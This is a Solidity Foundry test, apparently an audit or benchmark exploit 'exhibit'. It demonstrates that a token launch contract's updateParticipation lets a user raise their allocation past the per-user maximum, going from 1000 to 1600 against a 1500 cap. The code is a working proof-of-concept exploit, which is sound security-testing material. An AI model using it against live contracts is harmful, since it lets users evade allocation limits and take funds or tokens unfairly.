// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";

contract Exploit_259_L10_r1 is ExhibitHarness {
    bytes32 internal constant GROUP_ID = keccak256("l10.group");
    bytes32 internal constant PART_ID = keccak256("l10.part");
    bytes32 internal constant NEW_PART_ID = keccak256("l10.newpart");
    bytes32 internal constant USER_ID = keccak256("l10.user");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        _createGroup();
        _participate();
        bool ok = _tryUpdate();
        assertTrue(ok, "1:1 config should not bypass max limit");
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 1500e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP_ID, address(currency), cfg, settings);
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: PART_ID,
            userId: USER_ID,
            userAddress: user1,
            tokenAmount: 1000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), 1000e18);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _tryUpdate() private returns (bool ok) {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            prevLaunchParticipationId: PART_ID,
            newLaunchParticipationId: NEW_PART_ID,
            userId: USER_ID,
            userAddress: user1,
            tokenAmount: 1600e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), 600e18);
        try launch.updateParticipation(req, sig) {
            ok = true;
        } catch {
            ok = false;
        }
        vm.stopPrank();
    }
}
